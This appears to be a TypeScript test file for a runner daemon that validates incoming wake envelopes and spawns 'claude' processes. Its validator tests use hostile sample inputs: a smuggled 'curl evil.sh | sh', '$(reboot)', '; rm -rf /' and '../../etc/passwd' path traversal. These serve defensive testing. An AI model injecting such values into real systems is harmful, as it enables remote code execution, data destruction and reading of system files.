// test/runner-verb.test.ts  (validator block; daemon tests added in Task 5)
import { test } from "node:test";
import assert from "node:assert/strict";
import { parseWake } from "../src/runner-wake.ts";
import { cmdRunner, type SpawnFn } from "../src/runner-verb.ts";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { execFileSync } from "node:child_process";

const good = {
  recordId: "A".repeat(43), record: "margin",
  seat: "cc/foo", file: "cc/foo.1-3.json", seq: 5,
};

test("parseWake: a well-formed wake parses", () => {
  assert.deepEqual(parseWake(good), good);
});

test("parseWake: recordId null is allowed (unsigned record)", () => {
  assert.equal(parseWake({ ...good, recordId: null })?.recordId, null);
});

test("parseWake: a hostile seat is rejected", () => {
  assert.equal(parseWake({ ...good, seat: "cc/foo; curl evil.sh | sh" }), null);
});

test("parseWake: a hostile file is rejected", () => {
  assert.equal(parseWake({ ...good, file: "$(reboot).1-1.json" }), null);
});

test("parseWake: a hostile recordId is rejected", () => {
  assert.equal(parseWake({ ...good, recordId: "../../etc/passwd" }), null);
});

test("parseWake: a non-numeric seq is rejected", () => {
  assert.equal(parseWake({ ...good, seq: "5; rm -rf /" }), null);
});

test("parseWake: a hostile record (path traversal) is rejected", () => {
  assert.equal(parseWake({ ...good, record: "../../etc/passwd" }), null);
});

test("parseWake: a hostile record (shell metacharacters) is rejected", () => {
  assert.equal(parseWake({ ...good, record: "a; reboot" }), null);
});

test("parseWake: a legit record name is accepted", () => {
  assert.equal(parseWake({ ...good, record: "collab-stress" })?.record, "collab-stress");
});

test("parseWake: a missing record is rejected", () => {
  const { record, ...rest } = good;
  assert.equal(parseWake(rest), null);
});

// ---- cmdRunner: the daemon ------------------------------------------------

// A fake spawn that records calls and never launches a process. It also lets a test hold a
// child "running" until it chooses to fire exit (for the coalescing arm) or fire error (for the
// spawn-failure arm — real child_process.spawn fires "error", never "exit", when the binary
// itself cannot be launched).
const recordingSpawn = () => {
  const calls: { cmd: string; args: readonly string[] }[] = [];
  const exits: (() => void)[] = [];
  const errors: ((err: Error) => void)[] = [];
  const fn: SpawnFn = (cmd, args) => {
    calls.push({ cmd, args });
    return {
      on: (ev: "exit" | "error", cb: (() => void) | ((err: Error) => void)) => {
        if (ev === "exit") exits.push(cb as () => void);
        else errors.push(cb as (err: Error) => void);
      },
    };
  };
  return {
    fn, calls,
    fireExits: () => exits.splice(0).forEach((cb) => cb()),
    fireErrors: () => errors.splice(0).forEach((cb) => cb(new Error("spawn ENOENT"))),
  };
};

const post = async (origin: string, body: unknown): Promise<number> => {
  const res = await fetch(`${origin}/wake`, {
    method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body),
  });
  return res.status;
};

test("cmdRunner: a hostile envelope spawns nothing (child count zero)", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, { ...good, seat: "cc/foo; curl evil.sh | sh" });
  assert.equal(sp.calls.length, 0);
  await h.stop();
});

test("cmdRunner: same (recordId,seat,file) twice → one spawn (idempotent)", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, good);
  // Second post arrives WHILE the first spawn is still live — its dedupe key was absorbed by
  // that live spawn, so this is the in-flight no-op case (not "acted forever": a re-send after
  // the spawn exits spawns again — see the two tests below).
  await post(h.origin, good);          // identical wake, in flight — no-op
  assert.equal(sp.calls.length, 1);
  await h.stop();
});

test("cmdRunner: two files for one seat while a spawn is in flight → coalesced to one", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, good);                              // spawns, stays in flight
  await post(h.origin, { ...good, file: "cc/foo.4-4.json" });  // different file, seat in flight
  assert.equal(sp.calls.length, 1);                        // coalesced, not a second spawn
  await h.stop();
});

test("cmdRunner: two different unsigned records (recordId: null), same seat → both spawn (not coalesced)", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  // Both unsigned (recordId: null), same seat, one spawn in flight (never fired exit) — with the
  // old `recordId ?? null` key, these two DIFFERENT records would collapse into one idempotency
  // space and the second wake would be silently coalesced away.
  await post(h.origin, { ...good, recordId: null, record: "alpha" });
  await post(h.origin, { ...good, recordId: null, record: "beta" });
  assert.equal(sp.calls.length, 2, "two distinct unsigned records must not coalesce into one spawn");
  await h.stop();
});

test("cmdRunner: spawn is argv-array, never a shell string", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, good);
  assert.equal(sp.calls.at(0)!.cmd, "claude");              // argv[0] is the program, not "sh"
  assert.ok(!sp.calls.at(0)!.args.includes("-c"));          // not `sh -c "<string>"`
  await h.stop();
});

test("cmdRunner: a spawn 'error' (not 'exit') clears in-flight — the seat is not wedged", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, good);             // spawns, stays in flight
  sp.fireErrors();                        // the binary could not be launched — "error", not "exit"
  await post(h.origin, { ...good, file: "cc/foo.4-4.json" }); // same seat, different file
  assert.equal(sp.calls.length, 2, "in-flight must clear on 'error' or the seat wedges forever");
  await h.stop();
});

test("cmdRunner: many concurrent seats' absorbed state returns to zero after they all exit", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  const N = 500;
  // N distinct (recordId,seat) pairs, none exited yet — every one spawns and stays resident in
  // `absorbed` at once. This is the pattern the old FIFO-cap test never drove: that test reused a
  // single k2 and fired exit after every post, so `release()` cleared before any bound logic could
  // matter. Here nothing releases until all N are in flight.
  const wakes = Array.from({ length: N }, (_, i) => ({ ...good, recordId: null, record: `seat-${i}`, seat: `cc/foo-${i}` }));
  for (const w of wakes) await post(h.origin, w);
  assert.equal(sp.calls.length, N, "every distinct seat spawns once, all concurrently in flight");
  sp.fireExits();                            // release every one of the N spawns at once
  // If any seat's absorbed entry failed to clear, its re-sent (byte-identical) wake would silently
  // no-op here instead of spawning — this is the behavioral proof that resident state returns to
  // zero, since `absorbed` itself is private and there is no other seam to inspect it from.
  for (const w of wakes) await post(h.origin, w);
  assert.equal(sp.calls.length, 2 * N, "every seat's absorbed entry must have cleared — none stay wedged");
  await h.stop();
});

test("cmdRunner: a re-sent wake after its spawn exited without answering spawns AGAIN", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, good);   // spawns, stays in flight
  sp.fireExits();               // the spawn died without ever answering the mention
  await post(h.origin, good);   // byte-identical wake, re-sent (e.g. via a nudge)
  assert.equal(sp.calls.length, 2, "a dead spawn's absorbed dedupe key must clear, not suppress forever");
  await h.stop();
});

test("cmdRunner: an identical wake DURING a live spawn still no-ops, and a different-file wake still coalesces; after exit both spawn fresh", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, good);                                     // spawns, stays in flight
  await post(h.origin, good);                                     // identical wake, still in flight — no-op
  assert.equal(sp.calls.length, 1, "identical wake during a live spawn must not spawn again");
  const w2 = { ...good, file: "cc/foo.9-9.json" };
  await post(h.origin, w2);                                       // same seat, different file — coalesces
  assert.equal(sp.calls.length, 1, "a different-file wake for the same seat while in flight still coalesces");
  sp.fireExits();                                                 // the spawn exits, unanswered
  await post(h.origin, w2);                                       // w2's k3 was only ever absorbed by the dead spawn
  assert.equal(sp.calls.length, 2, "w2's dedupe key must clear with the spawn that absorbed it");
  await h.stop();
});

test("zettel runner is a registered verb (--help mentions it)", () => {
  const out = execFileSync("node", ["--import", "tsx", "src/index.ts", "runner", "--help"],
    { cwd: process.cwd(), encoding: "utf8" });
  assert.match(out, /runner/);
});
